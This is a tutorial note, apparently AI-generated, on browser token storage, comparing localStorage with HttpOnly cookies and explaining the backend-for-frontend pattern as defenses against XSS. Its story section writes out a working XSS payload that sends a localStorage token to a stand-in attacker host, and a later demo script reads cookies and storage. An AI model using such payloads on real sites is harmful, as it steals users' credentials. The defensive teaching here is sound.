---
type: concept
status: draft
sources: ["[[src 2026-11-29 auth-concepts docs]]"]
created: 2026-11-29
updated: 2026-11-29
verified:
review_after: 2027-05-29
generated_by: "claude-opus-5-5 · high · Claude Code (T3 Code)"
levels: [junior, mid]
aliases: [localStorage vs cookie, where to store JWT, httpOnly cookie vs localStorage, XSS impact, BFF, backend for frontend]
tags: [auth, security, xss, cookies, tokens]
---

# Auth Concepts Token Storage and XSS

> [!abstract] In one breath
> In a browser, keep credentials where JavaScript **can't read them**: an `HttpOnly; Secure; SameSite` cookie, with tokens held by the server (a **BFF**, backend for frontend). Never `localStorage`.
> But be honest about the limit: an XSS bug can't *steal* an HttpOnly cookie, yet it can still *use* it by sending requests from your page. Preventing XSS is the real defense.

## The story

A developer on the job board suggests: "Let's store the JWT in `localStorage` and attach it to every `fetch`." It's the most copied pattern on the web.
Then a job description field renders unescaped HTML, and an employer posts a job containing `<img src=x onerror="fetch('https://evil.example/?t='+localStorage.access_token)">`. Every candidate who views the job hands over their token.
**XSS** (cross-site scripting) means attacker-controlled script running inside your page. RFC 10017: "the malicious JavaScript code has the same privileges as the legitimate application code".[^1]

## The picture

```mermaid
flowchart TD
  X["Injected script runs on jobs.example"] --> Q{"Where is the credential?"}
  Q -->|"localStorage / sessionStorage"| L["Read it and send it away<br/>works later, from anywhere"]
  Q -->|"JS-readable cookie"| C["document.cookie reads it<br/>same as localStorage"]
  Q -->|"HttpOnly cookie"| H["Can't read it<br/>but can still send requests<br/>from the open page"]
  Q -->|"Tokens only on the server (BFF)"| B["Nothing to steal<br/>can only act while the page is open"]
```
*Storage choice decides whether XSS gives the attacker a portable credential or only a session that dies with the tab.*[^1][^2]

## How it works

### 1. What XSS can do, in order of damage
RFC 10017 lists the attacker's options once their script runs:[^3]
1. **Steal tokens** from storage once, or keep stealing fresh ones.
2. **Run a new login flow** silently and take the resulting tokens.
3. **Proxy requests** through the victim's browser: call your API as the user, with the browser attaching cookies or the app attaching tokens.

Option 3 "cannot be stopped or prevented by application-level security measures". It also works against HttpOnly session cookies.[^3]
OWASP adds: XSS can lead to "account impersonation, observing user behavior, loading external content, stealing sensitive data".[^4]

### 2. The storage options compared
| Where | Readable by injected JS? | Survives reload? | Verdict |
|---|---|---|---|
| `localStorage` | yes, any script on the origin | yes, forever | never for credentials[^2] |
| `sessionStorage` | yes | per tab | never for credentials[^2] |
| JS-written cookie | yes, and it's sent on page loads too | yes | not recommended[^5] |
| in-memory variable | in practice yes (prototype tampering) | no | weak; lost on reload[^5] |
| Web/Service Worker | no, but the app can be asked to use it | no persistent isolated store | niche[^5] |
| **`HttpOnly` cookie set by the server** | **no** | yes | **recommended**[^2] |

OWASP's rule, verbatim: "Do not store authentication tokens, session IDs, JWTs, refresh tokens, or any credential in `localStorage` or `sessionStorage`. … a single XSS vulnerability discloses every token. Use `HttpOnly; Secure; SameSite=Strict` cookies (preferred) or a Backend-for-Frontend (BFF) pattern."[^2]

### 3. What `HttpOnly` does and doesn't buy you
It "only protects the confidentiality of the cookie; the attacker cannot use it offline, outside of the context of an XSS attack".[^6]
That's still a big deal: a stolen `localStorage` token works from the attacker's laptop for its whole lifetime. An HttpOnly cookie can only be *used* while the victim has the page open, and it dies at logout or session expiry.

**Shown for real** (jsdom standing in for the browser): a cookie jar with an `HttpOnly` session cookie and a normal `theme` cookie, plus a token in `localStorage`. The injected script ran:
```ts
// the XSS payload: same powers as our own code
window.stolen = { cookie: document.cookie, localStorage: localStorage.getItem("access_token") }
```
| The script tried to… | Got |
|---|---|
| read `document.cookie` | `theme=dark` (no session) |
| read `localStorage` | `eyJhbGciOi…` (the whole token) |
| send a request from the page | the server received `session=s3cr3t; theme=dark` |

The last row is the proxying attack: the browser attaches the HttpOnly cookie anyway.

### 4. The job board's pattern: tokens stay on the server
- **Own login:** the session cookie from [[Auth Concepts Sessions and Cookies]]. No token in the browser at all.
- **"Sign in with Google":** the API is the OAuth client (a BFF). It keeps any provider tokens server-side, tied to the session, so "there are no tokens available to extract from the browser".[^7] See [[Auth Concepts OAuth and OIDC]].
- **Mobile app:** tokens in the OS keychain, not the web origin (see [[Auth Concepts Access and Refresh Tokens]]).

RFC 10017's BFF cookie rules: `Secure` and `HttpOnly` are MUST; `SameSite=Strict`, `Path=/`, no `Domain` and a name prefix like `__Host-Http-` are SHOULD.[^7]

### 5. Then prevent XSS itself
Storage only limits damage. RFC 10017's first line of defense: context-sensitive output encoding and sanitization, few unchecked third-party scripts, Subresource Integrity, and a nonce- or hash-based Content Security Policy.[^1]
For React apps, OWASP names the escape hatches that reintroduce XSS: `dangerouslySetInnerHTML` without sanitizing, and unvalidated URL values.[^4] See [[_React|React]] and [[_Web Platform|Web Platform]].

## Gotchas

> [!warning] Cookies bring CSRF back
> Moving the credential into a cookie means the browser sends it automatically, including on forged requests. Pair it with [[Auth Concepts CSRF and SameSite]].

> [!warning] "In memory" is not a safe place either
> A closure-held token can still leak: injected script can overwrite built-ins the closure calls (prototype poisoning) and read the arguments.[^5]

> [!warning] Don't host two apps on one origin
> `localStorage` and non-path-scoped data are shared across the whole origin. A second app on the same origin can read the first one's data.[^8]

> [!ai] Added context, not from a source
> Why this keeps coming up: tutorials store JWTs in `localStorage` because it's easy to attach as a `Bearer` header and avoids CSRF. The sources' position is that the XSS trade is worse: a CSRF bug is fixable with a header check, while an exfiltrated token is gone.

> [!ai] Verified (2026-11-29, jsdom 31.0.1, Node 24.22.3, TypeScript 7.0.2)
> The demo script passes `tsc --strict` and ran under `tsx`. jsdom's cookie jar applied `HttpOnly` exactly as described: `document.cookie` returned only `theme=dark`, `localStorage` returned the token, and an `XMLHttpRequest` from the page reached a local Node server carrying both cookies.
> jsdom is a browser simulation (*no topic yet*), not Chrome or Firefox; real-browser behavior is per the OWASP and RFC 10017 text.

## Check yourself

> [!question]- With the session in an HttpOnly cookie, what can an XSS payload still do?
> Send requests as the user from the open page (the browser attaches the cookie). It can't read the cookie or use it from elsewhere.

> [!question]- Why is a token in `localStorage` worse than an HttpOnly session cookie under XSS?
> It can be read and copied off the machine, then used from anywhere until it expires, even after the user closes the tab.

> [!question]- What is a BFF, in one sentence?
> A server-side part of your frontend that acts as the OAuth client, keeps all tokens, and gives the browser only an HttpOnly session cookie.

## Related

[[Auth Concepts Sessions and Cookies]] · [[Auth Concepts CSRF and SameSite]] · [[Auth Concepts OAuth and OIDC]] · [[Auth Concepts JWT]] · [[_Web Platform|Web Platform]] · [[_React|React]] · [[_Next.js|Next.js]]

[^1]: [[src 2026-11-29 auth-concepts docs]]: RFC 10017 §5 (The Threat of Malicious JavaScript)
[^2]: [[src 2026-11-29 auth-concepts docs]]: OWASP Session Management (HTML5 Web Storage API → The localStorage API, warning box)
[^3]: [[src 2026-11-29 auth-concepts docs]]: RFC 10017 §5.1 (Attack Scenarios), §5.1.4 (Proxying Requests via the User's Browser), §5.2 (Attack Consequences)
[^4]: [[src 2026-11-29 auth-concepts docs]]: OWASP XSS Prevention (Introduction; Framework Security)
[^5]: [[src 2026-11-29 auth-concepts docs]]: RFC 10017 §8 (Token Storage in the Browser: 8.1 Cookies, 8.2–8.3 Workers, 8.4 In-Memory)
[^6]: [[src 2026-11-29 auth-concepts docs]]: OWASP Session Management (HttpOnly Attribute)
[^7]: [[src 2026-11-29 auth-concepts docs]]: RFC 10017 §6.1 (Backend for Frontend), §6.1.3.2 (Cookie Security)
[^8]: [[src 2026-11-29 auth-concepts docs]]: OWASP HTML5 Security (Local Storage)

> [!lesson-nav] Auth Concepts · 7 of 11
> [[Auth Concepts Access and Refresh Tokens|← Previous]] · [[_Auth Concepts|Topic map]] · [[Auth Concepts OAuth and OIDC|Next → OAuth and OIDC]]
